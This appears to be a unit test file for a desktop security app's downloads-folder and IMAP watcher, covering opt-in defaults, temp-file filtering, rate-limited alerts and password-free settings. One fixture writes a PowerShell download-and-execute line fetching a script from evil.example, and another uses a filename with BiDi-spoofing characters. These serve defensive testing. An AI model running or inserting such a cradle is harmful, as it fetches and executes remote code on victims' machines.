"""Offscreen unit tests for FAZ 3 / PAKET 3G: Active Sentinel (Opt-In Downloads Watcher & Periodic IMAP)."""
from __future__ import annotations

import hashlib
import json
import os
import tempfile
import time
import unittest
from pathlib import Path
from unittest.mock import patch

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

from PySide6.QtWidgets import QApplication

from kalkan_ai.core.config import AppConfig
from kalkan_ai.core.resources import resource_path
from kalkan_ai.endpoint.active_sentinel import (
    SENTINEL_SETTINGS_KEY,
    NotificationRateLimiter,
    SeenFingerprintCache,
    SentinelConfig,
    compute_file_fingerprint,
    is_ignored_temp_file,
    normalize_imap_interval,
)
from kalkan_ai.engines.file_static_analyzer import FileStaticAnalysisReport
from kalkan_ai.ui.desktop.main_window import KalkanWindow
from kalkan_ai.ui.desktop.theme.tokens import DARK_TOKENS, LIGHT_TOKENS
from tests.qt_cleanup import cleanup_qt_widgets


class TestPkg3gActiveSentinel(unittest.TestCase):
    """Zero-network, isolated-temp-dir offscreen unit tests for PAKET 3G Active Sentinel."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.app = QApplication.instance() or QApplication([])

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="kalkan_pkg3g_")
        self.tmp_dir = Path(self._tmp.name)
        self.watch_dir = self.tmp_dir / "watched_downloads"
        self.watch_dir.mkdir(parents=True, exist_ok=True)
        self.win: KalkanWindow | None = None

    def tearDown(self) -> None:
        if self.win is not None:
            cleanup_qt_widgets(self.win)
            self.win = None
        else:
            cleanup_qt_widgets()
        self._tmp.cleanup()

    def _wait_for(self, predicate, *, timeout_s: float = 4.0) -> bool:
        deadline = time.monotonic() + timeout_s
        while time.monotonic() < deadline:
            self.app.processEvents()
            if predicate():
                return True
            time.sleep(0.02)
        self.app.processEvents()
        return bool(predicate())

    # 1. Varsayılan Kapalı (Opt-In), Geçici Uzantı Filtresi & Parmak İzi Tekilleştirme
    def test_opt_in_defaults_temp_file_filtering_and_fingerprint_dedup(self) -> None:
        cfg = SentinelConfig()
        self.assertFalse(cfg.downloads_enabled)
        self.assertFalse(cfg.imap_enabled)
        self.assertEqual(cfg.imap_interval_minutes, 15)
        self.assertTrue(cfg.tray_notifications)

        # Safe interval clamping
        self.assertEqual(normalize_imap_interval(15), 15)
        self.assertEqual(normalize_imap_interval(30), 30)
        self.assertEqual(normalize_imap_interval(60), 60)
        self.assertEqual(normalize_imap_interval(1), 15)
        self.assertEqual(normalize_imap_interval("invalid"), 15)

        # Temporary / partial / Office lock / hidden files ignored
        for ignored_name in (
            "setup.exe.crdownload",
            "archive.zip.part",
            "download.tmp",
            "video.mp4.partial",
            "installer.download",
            "doc.opdownload",
            "~$rapor.docx",
            ".hidden_temp",
            "desktop.ini",
            "Thumbs.db",
        ):
            self.assertTrue(is_ignored_temp_file(ignored_name), f"Expected ignored: {ignored_name}")

        for valid_name in ("invoice.pdf", "script.txt", "sample.eml", "report.docx"):
            self.assertFalse(is_ignored_temp_file(valid_name), f"Expected scannable: {valid_name}")

        # Empty (0-byte) file skipped; normal file fingerprinted; oversized rejected
        empty_f = self.watch_dir / "empty.txt"
        empty_f.write_bytes(b"")
        self.assertEqual(compute_file_fingerprint(empty_f), (None, "empty"))

        normal_f = self.watch_dir / "normal.txt"
        normal_f.write_text("hello world", encoding="utf-8")
        fp1, st1 = compute_file_fingerprint(normal_f)
        self.assertEqual(st1, "ok")
        self.assertIsNotNone(fp1)
        self.assertEqual(compute_file_fingerprint(normal_f, max_size_bytes=5), (None, "too_large"))

        # Deduplication & FIFO capacity limit
        cache = SeenFingerprintCache(max_entries=2)
        assert fp1 is not None
        cache.add(fp1)
        self.assertTrue(cache.contains(fp1))
        cache.add(("a", 1, 10))
        cache.add(("b", 2, 20))
        self.assertEqual(len(cache), 2)
        self.assertFalse(cache.contains(fp1))  # evicted oldest FIFO

    # 2. Salt Okunur Dosya Tespiti (Geçici Klasör): Eski Dosya Atlanır, Yeni Şüpheli Dosya Korunarak Analiz Edilir
    def test_readonly_downloads_detection_ignores_preexisting_and_preserves_file(self) -> None:
        preexisting = self.watch_dir / "old_preexisting.txt"
        preexisting.write_text("powershell -EncodedCommand SQBFAFgA", encoding="utf-8")

        self.win = KalkanWindow(config=AppConfig(data_dir=self.tmp_dir), auto_check_status=False, enable_tray=False)
        ctrl = self.win.sentinel_controller
        ctrl._debounce_ms = 40

        # Opt-in default: nothing watched at startup
        self.assertEqual(ctrl.status_code, "off")
        self.assertEqual(ctrl.watched_directories, [])

        analyzed: list[FileStaticAnalysisReport] = []
        alerts: list[tuple[str, str]] = []
        ctrl.file_analyzed.connect(analyzed.append)
        ctrl.alert_raised.connect(lambda t, b: alerts.append((t, b)))

        # Enable watcher on isolated temporary directory
        ctrl.update_config(
            SentinelConfig(
                downloads_enabled=True,
                downloads_dir=str(self.watch_dir),
                imap_enabled=False,
                tray_notifications=True,
            )
        )
        self.assertEqual(ctrl.status_code, "watching")
        self.assertEqual(len(ctrl.watched_directories), 1)

        # Pre-existing file must NOT be scanned when watcher activates
        self.assertEqual(ctrl.scan_directory_changes_now(), 0)
        self.assertEqual(len(analyzed), 0)

        # Drop an ignored partial download + a new suspicious file
        partial = self.watch_dir / "payload.exe.crdownload"
        partial.write_text("powershell -EncodedCommand AAAA", encoding="utf-8")

        suspicious = self.watch_dir / "dropper_test.txt"
        payload_bytes = (
            b"powershell.exe -EncodedCommand SQBFAFgA\n"
            b"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\n"
        )
        suspicious.write_bytes(payload_bytes)
        expected_sha256 = hashlib.sha256(payload_bytes).hexdigest()

        # Trigger scan (debounce also fires via QFileSystemWatcher, dedup prevents double scan)
        ctrl.scan_directory_changes_now()
        self.assertTrue(self._wait_for(lambda: len(analyzed) == 1))
        self.assertEqual(analyzed[0].file_name, "dropper_test.txt")
        self.assertTrue(len(analyzed[0].rule_matches) >= 1)
        self.assertIn(analyzed[0].risk_level, {"HIGH", "CRITICAL"})
        self.assertEqual(len(alerts), 1)

        # Re-scanning same unchanged file must NOT trigger a second scan
        self.assertEqual(ctrl.scan_directory_changes_now(), 0)

        # Strictly Read-Only (Tespit != Engelleme): file still exists untouched!
        self.assertTrue(suspicious.exists())
        self.assertEqual(hashlib.sha256(suspicious.read_bytes()).hexdigest(), expected_sha256)

    # 3. Demo Modu İzolasyonu: Demo Açılınca Duraklatılır, Çıkınca Devam Eder
    def test_demo_mode_pauses_and_resumes_active_sentinel(self) -> None:
        self.win = KalkanWindow(config=AppConfig(data_dir=self.tmp_dir), auto_check_status=False, enable_tray=False)
        ctrl = self.win.sentinel_controller
        ctrl.update_config(
            SentinelConfig(
                downloads_enabled=True,
                downloads_dir=str(self.watch_dir),
                imap_enabled=True,
                imap_interval_minutes=30,
            )
        )
        self.assertEqual(ctrl.status_code, "watching")
        self.assertEqual(len(ctrl.watched_directories), 1)
        self.assertTrue(ctrl.imap_timer_active)

        # Enter Demo Mode -> watcher & IMAP timer paused immediately
        self.assertTrue(self.win.demo_controller.enter_demo())
        self.assertEqual(ctrl.status_code, "paused_demo")
        self.assertTrue(ctrl.is_demo_paused)
        self.assertEqual(ctrl.watched_directories, [])
        self.assertFalse(ctrl.imap_timer_active)

        # Exit Demo Mode -> cleanly resumed
        self.assertTrue(self.win.demo_controller.exit_demo())
        self.assertEqual(ctrl.status_code, "watching")
        self.assertFalse(ctrl.is_demo_paused)
        self.assertEqual(len(ctrl.watched_directories), 1)
        self.assertTrue(ctrl.imap_timer_active)

    # 4. Periyodik IMAP Güvenli Degrade & Parola Koruması
    def test_periodic_imap_silent_skip_without_credentials_and_no_password_persisted(self) -> None:
        self.win = KalkanWindow(config=AppConfig(data_dir=self.tmp_dir), auto_check_status=False, enable_tray=False)
        ctrl = self.win.sentinel_controller
        ctrl.update_config(
            SentinelConfig(
                downloads_enabled=False,
                imap_enabled=True,
                imap_interval_minutes=15,
            )
        )

        # Clear any IMAP fields so no credentials exist in session
        self.win.email_page.imap_user.clear()
        self.win.email_page.imap_password.clear()

        skipped: list[str] = []
        ctrl.imap_tick_skipped.connect(skipped.append)

        # Must NEVER open modal dialogs or call _show_error
        with patch.object(self.win, "_show_error") as err_spy, patch.object(
            self.win, "scan_imap_inbox"
        ) as scan_spy:
            ran = ctrl.trigger_periodic_imap_check()
            self.assertFalse(ran)
            err_spy.assert_not_called()
            scan_spy.assert_not_called()

        self.assertEqual(skipped, ["no_credentials"])
        self.assertEqual(ctrl.last_imap_skip_reason, "no_credentials")

        # Persisted settings MUST contain ONLY non-sensitive preference keys (zero password/secret)
        saved = self.win.settings_repo.get(SENTINEL_SETTINGS_KEY)
        self.assertIsInstance(saved, dict)
        self.assertEqual(
            set(saved.keys()),
            {"downloads_enabled", "downloads_dir", "imap_enabled", "imap_interval_minutes", "tray_notifications"},
        )
        raw_json = json.dumps(saved).lower()
        for forbidden in ("password", "passwd", "secret", "token", "username"):
            self.assertNotIn(forbidden, raw_json)

        # Extra unknown/password fields passed to from_dict are stripped
        stripped = SentinelConfig.from_dict(
            {"downloads_enabled": True, "password": "LeakMe123!", "imap_interval_minutes": 60}
        )
        self.assertNotIn("password", stripped.to_dict())
        self.assertEqual(stripped.imap_interval_minutes, 60)

    # 5. Bildirim Hız Sınırı (Rate-Limit) & BiDi/Kontrol Karakteri Sanitizasyonu
    def test_notification_rate_limit_and_bidi_control_sanitization(self) -> None:
        now = [100.0]
        limiter = NotificationRateLimiter(cooldown_seconds=5.0, clock=lambda: now[0])
        self.assertEqual(limiter.allow_now(), (True, 0))
        self.assertEqual(limiter.allow_now(), (False, 1))
        self.assertEqual(limiter.allow_now(), (False, 2))
        now[0] = 106.0
        self.assertEqual(limiter.allow_now(), (True, 2))

        self.win = KalkanWindow(config=AppConfig(data_dir=self.tmp_dir), auto_check_status=False, enable_tray=False)
        ctrl = self.win.sentinel_controller
        ctrl._rate_limiter = NotificationRateLimiter(cooldown_seconds=5.0, clock=lambda: now[0])
        alerts: list[tuple[str, str]] = []
        ctrl.alert_raised.connect(lambda t, b: alerts.append((t, b)))

        malicious_report = FileStaticAnalysisReport(
            file_path=str(self.watch_dir / "bad.txt"),
            file_name="invoice\u202e\u200b\r\nhttps://evil.example/drop.exe",
            file_extension=".exe",
            size_bytes=512,
            risk_level="CRITICAL",
            double_extension=True,
        )

        # First alert fires & is sanitized (single-line, zero BiDi/zero-width, defanged)
        now[0] = 200.0
        self.assertTrue(ctrl._dispatch_alert(malicious_report))
        self.assertEqual(len(alerts), 1)
        title, body = alerts[0]
        for bad_ch in ("\u202e", "\u200b", "\r", "\n"):
            self.assertNotIn(bad_ch, title)
            self.assertNotIn(bad_ch, body)
        self.assertNotIn("https://evil.example", body)

        # Rapid follow-up alerts within 5s are suppressed
        now[0] = 201.0
        self.assertFalse(ctrl._dispatch_alert(malicious_report))
        now[0] = 202.0
        self.assertFalse(ctrl._dispatch_alert(malicious_report))
        self.assertEqual(len(alerts), 1)

        # After cooldown elapses, next alert fires with "+2" suppressed summary
        now[0] = 206.0
        self.assertTrue(ctrl._dispatch_alert(malicious_report))
        self.assertEqual(len(alerts), 2)
        self.assertIn("+2", alerts[1][1])

    # 6. SettingsDialog Entegrasyonu, i18n Paritesi, Canlı Durum Koruması & Temiz Kapanış
    def test_settings_dialog_sentinel_section_i18n_retranslate_and_clean_shutdown(self) -> None:
        tr_data = json.loads(resource_path("kalkan_ai", "locales", "tr.json").read_text(encoding="utf-8"))
        en_data = json.loads(resource_path("kalkan_ai", "locales", "en.json").read_text(encoding="utf-8"))
        self.assertEqual(set(tr_data.keys()), set(en_data.keys()))
        sentinel_keys = [k for k in tr_data if k.startswith("sentinel.")]
        self.assertGreaterEqual(len(sentinel_keys), 15)

        self.win = KalkanWindow(config=AppConfig(data_dir=self.tmp_dir), auto_check_status=False, enable_tray=False)
        dlg = self.win.open_settings_dialog()
        self.app.processEvents()

        # Active Sentinel card lives inside modular extra_sections_layout and starts opt-in OFF
        self.assertGreaterEqual(dlg.extra_sections_layout.count(), 1)
        self.assertFalse(dlg.sentinel_downloads_check.isChecked())
        self.assertFalse(dlg.sentinel_imap_check.isChecked())
        self.assertIn("Kapalı", dlg.sentinel_status_label.text())

        # Enable downloads monitoring on temp dir via controller/dialog
        self.win.sentinel_controller.update_config(
            SentinelConfig(
                downloads_enabled=True,
                downloads_dir=str(self.watch_dir),
                imap_enabled=False,
            )
        )
        self.app.processEvents()
        self.assertIn("İzleniyor", dlg.sentinel_status_label.text())

        # Switch TR -> EN -> TR preserves live status label & checkbox states
        self.win.i18n_controller.set_language("en")
        self.app.processEvents()
        self.assertIn("Active Sentinel", dlg.sentinel_section_label.text())
        self.assertIn("Watching", dlg.sentinel_status_label.text())

        self.win.demo_controller.enter_demo()
        self.app.processEvents()
        self.assertIn("Paused in Demo Mode", dlg.sentinel_status_label.text())

        self.win.i18n_controller.set_language("tr")
        self.app.processEvents()
        self.assertIn("Demo Modunda Duraklatıldı", dlg.sentinel_status_label.text())

        # Light/Dark theme switch succeeds cleanly
        dlg.apply_theme(DARK_TOKENS)
        dlg.apply_theme(LIGHT_TOKENS)

        # Clean shutdown stops all timers and clears watched directories
        self.win.sentinel_controller.shutdown()
        self.assertEqual(self.win.sentinel_controller.watched_directories, [])
        self.assertFalse(self.win.sentinel_controller.imap_timer_active)
        self.assertEqual(self.win.sentinel_controller.status_code, "off")


if __name__ == "__main__":
    unittest.main()
